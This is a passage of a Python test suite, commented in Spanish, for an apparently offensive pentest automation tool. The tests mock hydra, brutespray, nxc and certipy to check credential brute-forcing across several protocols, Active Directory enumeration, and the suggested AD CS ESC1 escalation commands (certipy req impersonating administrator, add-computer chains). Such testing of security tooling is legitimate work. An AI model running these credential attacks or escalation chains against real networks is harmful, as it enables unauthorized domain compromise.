        # hydra ("smb2://ip:1445") — antes SMB era el único protocolo que lo omitía SIEMPRE
        # (a diferencia de ssh/ftp), así que hydra atacaba el 445 por defecto en vez del real.
        _smb_port_cmds = []

        def _smb_port(cmd, timeout=None, quiet=False, **kw):
            _smb_port_cmds.append(cmd)
            return (0, "") if cmd[0] == "hydra" else (0, "")
        globals()["run_capture"] = _smb_port
        _hydra_bulk(_fp("reuse-smb", "x", [1445]), "smb", "10.0.0.1", 1445, None, ["jason"], ["Winter2024"], False, "FAKE_NXC", False)
        _hcmd = next(c for c in _smb_port_cmds if c[0] == "hydra")
        assert "smb2://10.0.0.1:1445" in _hcmd, _hcmd
    finally:
        globals()["hydra_bin"], globals()["run_capture"], globals()["nxc_bin"] = _rhb, _rrc_h, _rnb_h

    # ── brutespray: telnet/pop3/imap/redis/snmp/smtp — protocolos SIN módulo nxc/hydra propio,
    # Fase 5d (provided_creds_check) no los toca en absoluto (ver _BRUTESPRAY_EXTRA_PROTOS).
    # El fake de 'run_capture' escribe un brutespray-summary.json REAL (mismo esquema exacto
    # capturado corriendo el binario de verdad contra un HTTP Basic Auth y un SSH reales en
    # este mismo entorno — ver el comentario de brutespray_extra_creds_check) en el '-o
    # <outdir>' que reciba, para probar el parseo sin inventar el formato.
    _real_bsb, _real_rc_bs = globals()["brutespray_bin"], globals()["run_capture"]

    def _write_bs_json(outdir, hit=None):
        Path(outdir).mkdir(parents=True, exist_ok=True)
        results = [hit] if hit else []
        (Path(outdir) / "brutespray-summary.json").write_text(json.dumps({
            "start_time": "2026-01-01T00:00:00Z", "end_time": "2026-01-01T00:00:05Z",
            "total_attempts": 3, "successful_attempts": len(results),
            "failed_attempts": 3 - len(results), "connection_errors": 0,
            "authentication_errors": 3 - len(results), "success_rate": 33.33,
            "attempts_per_second": 1.0, "average_response_time": 1000000, "peak_concurrency": 0,
            "total_hosts": 1, "total_services": 1, "successful_results": results,
            "service_breakdown": {}, "host_breakdown": {}, "connection_error_hosts": {}}))

    _bs_cmds = []

    def _fake_bs_rc(cmd, timeout=None, quiet=False, **kw):
        if "-h" in cmd and "-o" not in cmd:   # #29: sonda de versión de _brutespray_bulk → simula v2
            return 0, "Usage of brutespray:\n  -no-tui\n  -summary\n  --output-format string"
        _bs_cmds.append(cmd)
        outdir = cmd[cmd.index("-o") + 1]
        joined = " ".join(cmd)
        if "telnet://" in joined:
            _write_bs_json(outdir, {"service": "telnet", "host": "10.0.0.1", "port": 23,
                                    "user": "admin", "password": "letmein", "time": "x",
                                    "duration": "10ms", "banner": "x"})
        elif "redis://" in joined and "-u" in cmd and "-p" in cmd:
            # Redis (confirmado contra un redis-server real): SOLO acierta en modo CRUCE
            # (-u/-p) — en modo '-C' (pares), cualquier usuario no vacío intenta un AUTH de
            # 2 argumentos (ACL de Redis 6+) que falla contra un requirepass normal, aunque
            # la contraseña sea correcta (bug real, ya corregido: brutespray_extra_creds_check
            # SIEMPRE fuerza cruce para redis, nunca -C). Por eso este fake NO acierta si ve
            # '-C' — simula fielmente el bug si _brutespray_bulk se llamara mal aquí.
            # 'user' sale vacío en successful_results aunque la contraseña SÍ se encontrara.
            _write_bs_json(outdir, {"service": "redis", "host": "10.0.0.1", "port": 6379,
                                    "user": "", "password": "R3disSecret", "time": "x",
                                    "duration": "1ms", "banner": ""})
        elif "redis://" in joined:
            _write_bs_json(outdir, None)   # '-C' (pares) para redis: el fake simula el bug real → sin acierto
        elif "snmp://" in joined and "-C" in cmd:
            # SNMP (confirmado contra un snmpd real): solo acierta si el community string
            # correcto viaja en el campo 'user' de un par -C (ver _brutespray_bulk/
            # brutespray_extra_creds_check) — aquí simula que SOLO 'goodcommunity' (el que
            # brutespray_extra_creds_check debe haber puesto en 'user') acierta.
            cfile = cmd[cmd.index("-C") + 1]
            pairs_txt = Path(cfile).read_text() if Path(cfile).exists() else ""
            if "goodcommunity:" in pairs_txt:
                _write_bs_json(outdir, {"service": "snmp", "host": "10.0.0.1", "port": 161,
                                        "user": "goodcommunity", "password": "palantir",
                                        "time": "x", "duration": "1ms", "banner": ""})
            else:
                _write_bs_json(outdir, None)
        else:
            _write_bs_json(outdir, None)   # resto de protocolos: sin acierto en este fake
        return 0, "Brutespray 2.7.6\nSuccess Rate: 33.33%\n"

    globals()["brutespray_bin"], globals()["run_capture"] = (lambda: "FAKE_BS"), _fake_bs_rc
    try:
        # (a) sin brutespray instalado: _brutespray_bulk (de bajo nivel) no ejecuta ni un
        # comando, [] limpio. brutespray_extra_creds_check (de más alto nivel) SÍ debe avisar
        # con un footprint 'missing' — hay credenciales Y un puerto de estos protocolos, así
        # que desaparecer en silencio escondería que telnet se quedó sin probar.
        globals()["brutespray_bin"] = lambda: None
        _rbt0 = _fp("reuse-telnet", "x", [23])
        assert _brutespray_bulk(_rbt0, "telnet", "10.0.0.1", 23, "telnet", [("a", "b")], None) == []
        assert _rbt0["steps"] == []
        _bs_missing = brutespray_extra_creds_check(
            "10.0.0.1", [{"port": 23, "name": "telnet", "scripts": {}}], [("a", "b")])
        assert len(_bs_missing) == 1 and "brutespray" in _bs_missing[0]["missing"]
        assert any("telnet" in t for _s, t in _bs_missing[0]["findings"])
        # Sin brutespray Y sin ningún puerto de estos protocolos: [] limpio, nada que avisar.
        assert brutespray_extra_creds_check(
            "10.0.0.1", [{"port": 22, "name": "ssh", "scripts": {}}], [("a", "b")]) == []
        # Sin brutespray Y sin credenciales: [] limpio tampoco.
        assert brutespray_extra_creds_check(
            "10.0.0.1", [{"port": 23, "name": "telnet", "scripts": {}}], []) == []
        globals()["brutespray_bin"] = lambda: "FAKE_BS"
        # (b) pares exactos (--user/--pass/--creds-file, '-C') → acierto + SECRETO NUNCA en el
        # cmd mostrado ni en el output guardado (igual que _hydra_bulk)
        _rbt = _fp("reuse-telnet", "x", [23])
        _hits = _brutespray_bulk(_rbt, "telnet", "10.0.0.1", 23, "telnet",
                                 [("admin", "wrong"), ("admin", "letmein")], None)
        assert _hits == [{"user": "admin", "password": "letmein"}]
        assert any("-C <2 par" in s["cmd"] for s in _rbt["steps"])
        assert all("letmein" not in s["cmd"] and "letmein" not in s["output"] for s in _rbt["steps"])
        # (c) bulk SIN no_bf (cruce real usuario×contraseña) → '-u fichero -p fichero', NINGÚN
        # usuario/contraseña literal en el cmd mostrado (solo el recuento)
        _rbt2 = _fp("reuse-telnet", "x", [23])
        _hits2 = _brutespray_bulk(_rbt2, "telnet", "10.0.0.1", 23, "telnet", None,
                                  (["admin", "root"], ["wrong", "letmein"], False))
        assert _hits2 == [{"user": "admin", "password": "letmein"}]
        assert any("-u <2 usuario" in s["cmd"] and "-p <2 contraseña" in s["cmd"] for s in _rbt2["steps"])
        # (d) bulk CON no_bf (emparejado 1:1, como --no-bruteforce) → también '-C', NO '-u/-p'
        _rbt3 = _fp("reuse-telnet", "x", [23])
        _brutespray_bulk(_rbt3, "telnet", "10.0.0.1", 23, "telnet", None,
                         (["admin", "root"], ["wrong", "letmein"], True))
        assert any("-C <2 par" in s["cmd"] for s in _rbt3["steps"])
        assert not any("-u <" in s["cmd"] for s in _rbt3["steps"])
        # (e) sin pares NI bulk → [] sin tocar brutespray en absoluto
        _bs_cmds.clear()
        assert _brutespray_bulk(_fp("reuse-telnet", "x", [23]), "telnet", "10.0.0.1", 23, "telnet", None, None) == []
        assert _bs_cmds == []

        # brutespray_extra_creds_check: construye los buckets por protocolo (solo los de
        # _BRUTESPRAY_EXTRA_PROTOS), discrimina imap/pop3 por PUERTO con el mismo criterio que
        # classify() (143/993→imap, 110/995→pop3), y deja el hallazgo con el secreto enmascarado.
        _bs_cmds.clear()
        _bsc = brutespray_extra_creds_check(
            "10.0.0.1",
            [{"port": 22, "name": "ssh", "scripts": {}},            # ssh: YA tiene módulo propio, se ignora aquí
             {"port": 23, "name": "telnet", "scripts": {}},
             {"port": 143, "name": "imap", "scripts": {}},
             {"port": 110, "name": "pop3", "scripts": {}}],
            [("admin", "letmein")])
        _protos = {f["proto"] for f in _bsc}
        assert _protos == {"reuse-telnet", "reuse-imap_pop3"}, _protos   # ssh NO entra (ya cubierto por hydra/nxc)
        _tfind = next(f for f in _bsc if f["proto"] == "reuse-telnet")
        assert any(s == "alta" and "TELNET" in t and "admin:letmein" in t for s, t in _tfind["findings"])
        _imcmds = [c for c in _bs_cmds if "imap://" in " ".join(c) or "pop3://" in " ".join(c)]
        assert any("imap://10.0.0.1:143" in " ".join(c) for c in _imcmds)   # 143 → imap
        assert any("pop3://10.0.0.1:110" in " ".join(c) for c in _imcmds)   # 110 → pop3
        assert all("letmein" not in " ".join(c) for c in _bs_cmds)   # el secreto NUNCA en el argv
        # Ningún puerto de _BRUTESPRAY_EXTRA_PROTOS presente → [] sin montar nada.
        assert brutespray_extra_creds_check(
            "10.0.0.1", [{"port": 22, "name": "ssh", "scripts": {}}], [("a", "b")]) == []
        # Sin credenciales en absoluto (ni creds ni bulk) → [] sin tocar brutespray.
        _bs_cmds.clear()
        assert brutespray_extra_creds_check(
            "10.0.0.1", [{"port": 23, "name": "telnet", "scripts": {}}], []) == []
        assert _bs_cmds == []

        # Redis: bug real (confirmado contra un redis-server real) — '-C usuario:pass' con
        # CUALQUIER usuario no vacío intenta un AUTH de 2 argumentos (ACL Redis 6+) que falla
        # contra un requirepass normal aunque la contraseña sea correcta; '-u/-p' (cruce) SÍ
        # acierta (brutespray ignora el usuario para servicios "solo contraseña"). Se prueba
        # con PARES EXPLÍCITOS (--user/--pass/--creds-file) a propósito — es justo el caso
        # que antes habría ido por '-C' y se habría roto en silencio.
        _bs_cmds.clear()
        _rfind = next(f for f in brutespray_extra_creds_check(
            "10.0.0.1", [{"port": 6379, "name": "redis", "scripts": {}}], [("x", "R3disSecret")])
            if f["proto"] == "reuse-redis")
        _redis_cmds = [c for c in _bs_cmds if "redis://" in " ".join(c)]
        assert all("-C" not in c for c in _redis_cmds)   # NUNCA -C para redis
        assert all("-u" in c and "-p" in c for c in _redis_cmds)   # SIEMPRE cruce
        assert any(s == "alta" and "(sin usuario):R3disSecret" in t for s, t in _rfind["findings"])
        assert not any("usuario sin identificar" in t for _s, t in _rfind["findings"])

        # SNMP: bug real (confirmado contra un snmpd real) — su módulo en modo legacy SOLO
        # prueba el candidato tal cual si va en 'user'; en 'password' lo pasa por MD5 antes
        # (nunca acertaría aunque el community string fuera correcto). Aquí se comprueba que
        # brutespray_extra_creds_check mete TODOS los candidatos (vengan de --user/--user-list
        # O --pass/--pass-list, da igual cuál use el operador) en el campo 'user' de los pares
        # -C — nunca en -p ni en -u/-p cruzados.
        _bs_cmds.clear()
        _sfind = next(f for f in brutespray_extra_creds_check(
            "10.0.0.1", [{"port": 161, "name": "snmp", "scripts": {}}], None,
            bulk=(["x"], ["badcommunity", "goodcommunity"], False))
            if f["proto"] == "reuse-snmp")
        assert any(s == "alta" and "community string: goodcommunity" in t for s, t in _sfind["findings"])
        assert not any("palantir" in t for s, t in _sfind["findings"])   # el relleno fijo NUNCA sale en el hallazgo
        _snmp_cmds = [c for c in _bs_cmds if "snmp://" in " ".join(c)]
        assert all("-u" not in c and "-p" not in c for c in _snmp_cmds)   # SIEMPRE -C, nunca -u/-p cruzados
        assert all("-C" in c for c in _snmp_cmds)
    finally:
        globals()["brutespray_bin"], globals()["run_capture"] = _real_bsb, _real_rc_bs

    # _creds_enum: una credencial aportada VÁLIDA enumera el dominio CON ella (shares/usuarios/
    # grupos/roasting), NO como null/guest — el fallo que motivó este cambio (antes -u/-p solo
    # se probaba como login). Fake de nxc (sin red): login válido SIN Pwn3d + salidas de enum;
    # comprueba que la enum usa la credencial (su -p apunta al fichero temporal, no a ''), que
    # el secreto NUNCA va en el argv, y que el roasting/los shares salen como hallazgo.
    _enr_cmds = []
    # '--trusted-for-delegation' se RETIRÓ (nxc lo dejó como stub '[REMOVED]'); ya no está en el loop
    # de módulos ni, por tanto, aquí. Delegación → ldapsearch unconstrained/constrained de _creds_enum.
    _ENUM_MODS = ("--shares", "--users", "--groups", "--pass-pol", "--rid-brute", "--admin-count",
                  "--password-not-required", "--spider")

    def _fake_enrich_rc(cmd, timeout=None, quiet=False, **kw):
        _enr_cmds.append(cmd)
        if "--shares" in cmd:
            return 0, "SMB 10.0.0.1 445 DC01 [+] inlanefreight\\wwhite:\nSMB 10.0.0.1 445 DC01 IT          READ"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "SMB 10.0.0.1 445 DC01 [+] (enum ok)"
        return 0, "SMB 10.0.0.1 445 DC01 [+] inlanefreight\\wwhite:Secret123"   # login válido, sin Pwn3d

    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_enrich_rc
    _real_rcp_enr = globals().get("_run_capture_progressive")
    globals()["_run_capture_progressive"] = lambda cmd, timeout=None, stall_timeout=None, quiet=False: _fake_enrich_rc(cmd, timeout=timeout, quiet=quiet)
    try:
        _eres = provided_creds_check(
            "10.0.0.1",
            [{"port": 445, "name": "microsoft-ds"}, {"port": 389, "name": "ldap"},
             {"port": 88, "name": "kerberos-sec"}],
            [("wwhite", "Secret123")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin2, _real_run_capture
        globals()["_run_capture_progressive"] = _real_rcp_enr
    assert any("smb" in c and "--users" in c for c in _enr_cmds)          # enum SMB CON la credencial
    assert all("Secret123" not in " ".join(c) for c in _enr_cmds)          # el secreto NUNCA va en el argv
    _usr = next(c for c in _enr_cmds if "smb" in c and "--users" in c)
    assert _usr[_usr.index("-p") + 1].endswith(".pw")                      # usó el fichero de la credencial, no -p ''
    # SMB y LDAP son protocolos distintos → _eres trae un footprint-dict POR CADA UNO (ver
    # docstring), no todo mezclado en un único índice [0] como antes del refactor. Sin dominio
    # conocido (domain=None) ni Kerberoast ni AS-REP corren (GetUserSPNs/GetNPUsers autenticados
    # necesitan 'domain/user:pass') — quedan como sugerencia manual, cubierto más abajo.
    assert len(_eres) == 2 and {r["proto"] for r in _eres} == {"reuse-smb", "reuse-ldap"}
    _ef = {(s, t) for r in _eres for s, t in r["findings"]}
    assert any("legible" in t and "IT" in t for s, t in _ef)

    # Regresión REAL: contra un lab HTB real y lento/cargado, 'nxc ldap' se cortó por el
    # timeout de 40s de la comprobación de credencial — la salida parcial no traía el '[+]'
    # de éxito aunque la credencial SÍ era válida (confirmado momentos después contra el
    # MISMO objetivo: el mismo comando tardó solo 3s). Sin el reintento, eso hacía que
    # _nxc_ok diera un falso "no funciona" y _creds_enum (--users/--groups/MAQ/trusts/
    # DCSync…) se saltara ENTERA para LDAP, en silencio. Aquí se simula exactamente eso: la
    # 1ª llamada por LDAP vuelve (None, salida parcial sin '[+]') como hace run_capture en un
    # timeout de verdad; la 2ª (el reintento con más margen) SÍ trae el '[+]'.
    _ldap_attempts = []

    def _fake_ldap_timeout_then_ok(cmd, timeout=None, quiet=False, **kw):
        # la comprobación BARE de la credencial es justo "nxc ldap ip -u wwhite -p <file>",
        # sin ninguna otra flag — _ENUM_MODS no basta para aislarla (-M maq/get-desc-users/
        # laps tampoco llevan ningún '--xxx' de _ENUM_MODS, pero SÍ son de _creds_enum, no
        # de esta comprobación) — de ahí comparar la FORMA exacta del cmd, no solo excluir
        # _ENUM_MODS.
        if len(cmd) == 7 and cmd[:6] == ["FAKE_NXC", "ldap", "10.0.0.1", "-u", "wwhite", "-p"]:
            _ldap_attempts.append(timeout)
            if len(_ldap_attempts) == 1:
                return None, "LDAP 10.0.0.1 389 DC01 [*] Windows Server 2019 (name:DC01)"   # timeout: sin '[+]'
            return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"   # reintento: SÍ entra
        if "--shares" in cmd:
            return 0, "SMB 10.0.0.1 445 DC01 [+] inlanefreight\\wwhite:\nSMB 10.0.0.1 445 DC01 IT          READ"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "SMB 10.0.0.1 445 DC01 [+] inlanefreight\\wwhite:Secret123"

    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_ldap_timeout_then_ok
    try:
        _tres = provided_creds_check(
            "10.0.0.1",
            [{"port": 445, "name": "microsoft-ds"}, {"port": 389, "name": "ldap"},
             {"port": 88, "name": "kerberos-sec"}],
            [("wwhite", "Secret123")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin2, _real_run_capture
    assert _ldap_attempts == [40, 120]   # 1er intento al timeout normal, el reintento con MÁS margen
    _tldap = next(r for r in _tres if r["proto"] == "reuse-ldap")
    assert any(s == "alta" and "wwhite" in t for s, t in _tldap["findings"])   # la credencial SÍ cuenta como válida
    assert any("--users" in c for c in [s["cmd"] for s in _tldap["steps"]])   # _creds_enum SÍ corrió (no se saltó)

    # Regresión REAL (distinta de la de arriba): salida COMPLETAMENTE VACÍA (ni banner, ni '[+]',
    # ni STATUS_LOGON_FAILURE) en la comprobación de la credencial — no es un timeout con salida
    # parcial, es que nxc no respondió NADA. El reintento de este caso usaba el MISMO margen
    # corto (40s) del 1er intento en vez de los 120s de margen del caso de arriba — contra un
    # pivot/objetivo cargado, 40+40=80s podía no bastar ni para el login, y una credencial que SÍ
    # era válida (confirmada a mano segundos después) se descartaba como "no responde" antes de
    # que _creds_enum llegara a intentar --users/--shares con ella.
    _smb_attempts = []

    def _fake_smb_empty_then_ok(cmd, timeout=None, quiet=False, **kw):
        if len(cmd) == 7 and cmd[:6] == ["FAKE_NXC", "smb", "10.0.0.1", "-u", "wwhite", "-p"]:
            _smb_attempts.append(timeout)
            if len(_smb_attempts) == 1:
                return 1, ""   # completamente vacío: ni éxito ni mensaje de fallo
            return 0, "SMB 10.0.0.1 445 DC01 [+] inlanefreight\\wwhite:Secret123"   # reintento: SÍ responde
        if "--shares" in cmd:
            return 0, "SMB 10.0.0.1 445 DC01 [+] inlanefreight\\wwhite:\nSMB 10.0.0.1 445 DC01 IT          READ"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "SMB 10.0.0.1 445 DC01 [+] (enum ok)"
        return 0, "SMB 10.0.0.1 445 DC01 [+] inlanefreight\\wwhite:Secret123"

    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_smb_empty_then_ok
    try:
        _eres2 = provided_creds_check("10.0.0.1", [{"port": 445, "name": "microsoft-ds"}], [("wwhite", "Secret123")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin2, _real_run_capture
    assert _smb_attempts == [40, 120]   # 1er intento al timeout normal, el reintento con el MISMO margen que el otro caso
    _tsmb = next(r for r in _eres2 if r["proto"] == "reuse-smb")
    assert any(s == "alta" and "wwhite" in t for s, t in _tsmb["findings"])
    assert any("--users" in c for c in [s["cmd"] for s in _tsmb["steps"]])

    # Certipy (AD CS): la rama LDAP de _creds_enum dispara 'certipy find -vulnerable' SOLO
    # si hay credencial válida + dominio YA resuelto (domain=…) + certipy instalado — sin
    # dominio se queda en sugerencia manual (placeholder "DOMINIO") y NUNCA se ejecuta a
    # ciegas; y si encuentra una plantilla vulnerable, 'certipy req' (escalada activa:
    # pide un certificado) solo se SUGIERE, nunca se encadena solo — igual que el resto
    # de pasos activos (p. ej. el volcado de NTDS): se detectan y se sugieren, nunca se
    # encadenan solos (palantir termina donde empieza la explotación activa/destructiva).
    _real_certipy_bin = globals()["certipy_bin"]
    _certipy_cmds = []

    def _fake_ldap_with_certipy(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY":
            _certipy_cmds.append(cmd)
            return 0, ("[*] Finding certificate templates\n"
                       "[!] Vulnerable Certificate Templates: ESC1\n"
                       "    Template Name                      : VulnTemplate\n"
                       "[*] Found 1 Certificate Authority(s)\n"
                       "Certificate Authorities\n    0\n      CA Name  : corp-DC01-CA\n")
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"   # login válido, sin Pwn3d

    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_with_certipy, (lambda: "FAKE_CERTIPY"))
    try:
        _cres = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                     [("wwhite", "Secret123")], domain="inlanefreight.local")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    assert len(_certipy_cmds) == 1
    assert "wwhite@inlanefreight.local" in _certipy_cmds[0]
    assert "Secret123" in " ".join(_certipy_cmds[0])   # certipy no admite -p por fichero: va literal en el argv REAL…
    _cfind = next(r for r in _cres if r["proto"] == "reuse-ldap")
    _cstep = next(s for s in _cfind["steps"] if "certipy find" in s["cmd"])
    assert "Secret123" in _cstep["cmd"]   # el comando GUARDADO/mostrado también lo muestra por defecto (--hide-secrets lo enmascara)
    assert any(sev == "critica" and "ESC1" in t for sev, t in _cfind["findings"])
    assert any("certipy req" in n and "ESC1" in n for n in _cfind["next"])   # sugerencia MANUAL, nunca ejecutado
    # 2.10.0 G1: el 'certipy req' lleva los nombres REALES de CA/plantilla de la salida (no placeholders)
    _req_n = next(n for n in _cfind["next"] if "certipy req" in n and "ESC1" in n)
    assert "corp-DC01-CA" in _req_n and "VulnTemplate" in _req_n
    assert "CA_NAME" not in _req_n and "TEMPLATE" not in _req_n   # sustituidos de verdad
    # 2.19.2: ESC1 DEBE pedir el cert SUPLANTANDO a administrator (-upn) — sin ese flag solo pides un
    # cert tuyo y NO hay escalada (bug real: el comando en vivo lo omitía aunque la ref estática sí lo lleva).
    assert "-upn administrator@inlanefreight.local" in _req_n, _req_n
    assert "DOMAIN_SID-500" in _req_n   # aviso del -sid para DCs parcheados (CVE-2022-26931)
    # 2.10.0 G4: -ns apunta al DC (DNS de AD) tanto en el argv REAL como en el comando mostrado
    assert "-ns" in _certipy_cmds[0] and "-ns 10.0.0.1" in _cstep["cmd"]
    # 2.10.0 G2 + 2.19.2: tras 'certipy req', autenticar con el .pfx emitido; en ESC1 el .pfx es
    # administrator.pfx (certipy lo nombra según el UPN pedido), no el del propio usuario.
    assert any("certipy auth -pfx administrator.pfx" in n for n in _cfind["next"]), _cfind["next"]
    # El hallazgo crítico de AD CS lleva su cadena CONCRETA vinculada (_cmd_for: req → auth), para
    # que quick_wins muestre ESO y no los primeros-N genéricos del pool LDAP (bloodhound/GetNPUsers…).
    _adcs_key = next(t for s, t in _cfind["findings"] if s == "critica" and "plantilla(s) vulnerable" in t)
    _adcs_cmds = _cfind.get("_cmd_for", {}).get(_adcs_key, [])
    assert any("certipy req" in c for c in _adcs_cmds) and any("certipy auth -pfx" in c for c in _adcs_cmds), _adcs_cmds
    # 2.10.0 G5: variante -json/-enabled/-hide-admins para ESCs no marcados por -vulnerable
    assert any("-enabled" in n and "-hide-admins" in n and "-json" in n for n in _cfind["next"])
    # 2.10.0: con credencial LDAP válida, además de BloodHound se sugieren ldeep (volcado offline)
    # y la enum pasiva de SCCM — con la credencial REAL rellenada y dominio ya resuelto (H5: antes
    # salía un '-p PASS' literal que, con el usuario ya sustituido, no autenticaba al pegarlo).
    _bh_n = next(n for n in _cfind["next"] if "--bloodhound" in n)
    _ldeep_n = next(n for n in _cfind["next"] if "ldeep ldap" in n)
    _sccm_n = next(n for n in _cfind["next"] if "-M sccm" in n)
    assert "-p Secret123 --bloodhound" in _bh_n and " -p PASS " not in _bh_n, _bh_n
    assert "inlanefreight.local" in _ldeep_n and "-p Secret123" in _ldeep_n and "-p PASS" not in _ldeep_n, _ldeep_n
    assert "sccmhunter" in _sccm_n and "-p Secret123" in _sccm_n and "-p PASS" not in _sccm_n, _sccm_n   # credencial real

    # Cruce ESC1 + MachineAccountQuota>0: certipy find no dice a qué grupo está restringida la
    # plantilla, así que la sugerencia sale condicionada a "si el certipy req de arriba falla con
    # TEMPLATE_DENIED" — nunca se afirma que la plantilla esté restringida de verdad. Hace falta
    # TENER AMBAS señales (ESC1 Y MAQ>0) para que salga: el fixture de arriba ya prueba ESC1 solo
    # (sin MAQ en su salida) y confirma que esto NO aparece ahí.
    def _fake_ldap_esc1_maq(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY":
            return 0, ("[*] Finding certificate templates\n"
                       "[!] Vulnerable Certificate Templates: ESC1\n"
                       "    Template Name                      : VulnTemplate\n"
                       "[*] Found 1 Certificate Authority(s)\n"
                       "Certificate Authorities\n    0\n      CA Name  : corp-DC01-CA\n")
        if "-M" in cmd and "maq" in cmd:
            return 0, "LDAP 10.0.0.1 389 DC01 [+] MachineAccountQuota: 10"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"

    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_esc1_maq, (lambda: "FAKE_CERTIPY"))
    try:
        _emres = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                      [("wwhite", "Secret123")], domain="inlanefreight.local")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    _emfind = next(r for r in _emres if r["proto"] == "reuse-ldap")
    _esc1_maq_next = [n for n in _emfind["next"] if "TEMPLATE_DENIED" in n]
    assert len(_esc1_maq_next) == 1   # solo UNA (no una por cada ESCx si hubiera varias)
    assert "add-computer" in _esc1_maq_next[0] and "Domain Computers" in _esc1_maq_next[0]
    assert "-sid DOMAIN_SID-500" in _esc1_maq_next[0]
    assert "DELETE=True" in _esc1_maq_next[0]
    assert "Secret123" in _esc1_maq_next[0]   # la credencial del operador, en claro por defecto (--hide-secrets la enmascara)
    assert not any("TEMPLATE_DENIED" in n for n in _cfind["next"])   # el fixture SOLO-ESC1 de arriba no la dispara (sin MAQ)

    # certipy con HASH: las SUGERENCIAS deben mostrar '-hashes' (certipy ya no acepta '-H', que es
    # de nxc/evil-winrm) — bug real reportado en vivo (HTB Fluffy). El comando EJECUTADO ya usaba
    # '-hashes'; el bug era lo que se ENSEÑA en next[]/steps (interpolaba shown_sec='-H').
    def _fake_ldap_certipy_hash(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY":
            return 0, ("[*] Finding certificate templates\n"
                       "[!] Vulnerable Certificate Templates: ESC1\n"
                       "    Template Name                      : VulnTemplate\n"
                       "[*] Found 1 Certificate Authority(s)\n"
                       "Certificate Authorities\n    0\n      CA Name  : corp-DC01-CA\n")
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\winrm_svc:aad3b435..."
    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_certipy_hash, (lambda: "FAKE_CERTIPY"))
    try:
        _chres = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                      [("winrm_svc", "33bd09dcd697600edf6b3a7af4875767")], domain="fluffy.htb", is_hash=True)
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    _chfind = next(r for r in _chres if r["proto"] == "reuse-ldap")
    _chstep = next(s for s in _chfind["steps"] if "certipy find" in s["cmd"])
    assert "-hashes " in _chstep["cmd"] and " -H " not in _chstep["cmd"], _chstep["cmd"]   # certipy: -hashes, nunca -H
    assert all(" -H " not in n for n in _chfind["next"] if "certipy" in n), [n for n in _chfind["next"] if "certipy" in n and " -H " in n]
    _creq_h = next(n for n in _chfind["next"] if "certipy req" in n and "ESC1" in n)
    assert "-hashes " in _creq_h, _creq_h   # el certipy req sugerido también con -hashes

    # Binario 'certipy-ad' (Kali): es el MISMO tool que 'certipy' (pip), pero el comando se llama
    # 'certipy-ad'. En una Kali que solo tiene certipy-ad, los comandos MOSTRADOS deben decir
    # 'certipy-ad' — si no, el operador copia 'certipy find' → command not found (visto en vivo:
    # fluffy). Se llama a _creds_enum directo (como los demás _ceres) para esquivar el dedup de
    # provided_creds_check; fixture que reconoce cmd[0]=='certipy-ad'.
    def _fake_certipy_ad(cmd, timeout=None, quiet=False, **kw):
        if cmd and cmd[0] == "certipy-ad":
            return 0, ("[*] Finding certificate templates\n"
                       "[!] Vulnerable Certificate Templates: ESC1\n"
                       "    Template Name                      : VulnTemplate\n"
                       "[*] Found 1 Certificate Authority(s)\n"
                       "Certificate Authorities\n    0\n      CA Name  : corp-DC01-CA\n")
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.2 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.2 389 DC01 [+] fluffy\\winrm_svc:aad3b435..."
    _real_rc_cad, _real_cb_cad = run_capture, globals().get("certipy_bin")
    globals()["run_capture"], globals()["certipy_bin"] = _fake_certipy_ad, (lambda: "certipy-ad")
    _cadres = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_cadres, "FAKE_NXC", "ldap", "10.0.0.2", "winrm_svc",
                    "33bd09dcd697600edf6b3a7af4875767", True, False, True, 389, 389, None, domain="fluffy.htb")
    finally:
        globals()["run_capture"], globals()["certipy_bin"] = _real_rc_cad, _real_cb_cad
